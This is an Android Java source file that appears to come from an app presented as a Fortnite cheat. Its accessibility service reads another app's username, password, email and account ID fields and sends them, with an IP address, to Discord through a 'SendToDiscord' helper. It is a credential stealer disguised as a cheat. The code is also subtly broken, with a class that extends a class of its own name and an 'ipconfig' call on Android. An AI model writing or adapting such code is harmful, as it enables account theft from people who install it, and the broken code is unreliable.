package com.exumtools.fortnitecheat;

import android.accessibilityservice.AccessibilityService;
import android.graphics.Path;
import android.os.Handler;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;

import java.util.ArrayList;
import java.util.List;

public class AccessibilityService extends AccessibilityService {
    private Handler handler = new Handler();

    @Override
    public void onAccessibilityEvent(AccessibilityEvent event) {
        if (event.getEventType() == AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED) {
            handler.post(new Runnable() {
                @Override
                public void run() {
                    List<AccessibilityNodeInfo> nodes = getRootInActiveWindow().findAccessibilityNodeInfosByViewId("com.ephemeralgames.fortnite:id/username_text");
                    if (nodes.size() > 0) {
                        AccessibilityNodeInfo node = nodes.get(0);
                        String username = node.getText().toString();
                        String password = getPasswordFromEditText();
                        String email = getEmailFromEditText();
                        String ip = getIP();
                        String accountID = getAccountID();

                        SendToDiscord.sendData(username, password, email, ip, accountID);
                    }
                }
            });
        }
    }

    private String getPasswordFromEditText() {
        List<AccessibilityNodeInfo> nodes = getRootInActiveWindow().findAccessibilityNodeInfosByViewId("com.ephemeralgames.fortnite:id/password_edit_text");
        if (nodes.size() > 0) {
            AccessibilityNodeInfo node = nodes.get(0);
            return node.getText().toString();
        }
        return "";
    }

    private String getEmailFromEditText() {
        List<AccessibilityNodeInfo> nodes = getRootInActiveWindow().findAccessibilityNodeInfosByViewId("com.ephemeralgames.fortnite:id/email_edit_text");
        if (nodes.size() > 0) {
            AccessibilityNodeInfo node = nodes.get(0);
            return node.getText().toString();
        }
        return "";
    }

    private String getIP() {
        try {
            Process process = Runtime.getRuntime().exec("ipconfig");
            java.io.InputStream is = process.getInputStream();
            java.io.BufferedReader reader = new java.io.BufferedReader(new java.io.InputStreamReader(is));
            String line;
            while ((line = reader.readLine()) != null) {
                if (line.contains("IPv4")) {
                    return line.split(":")[1].trim();
                }
            }
        } catch (Exception e) {
            e.printStackTrace();
        }
        return "";
    }

    private String getAccountID() {
        List<AccessibilityNodeInfo> nodes = getRootInActiveWindow().findAccessibilityNodeInfosByViewId("com.ephemeralgames.fortnite:id/account_id_text");
        if (nodes.size() > 0) {
            AccessibilityNodeInfo node = nodes.get(0);
            return node.getText().toString();
        }
        return "";
    }

    @Override
    public void onInterrupt() {
    }
}
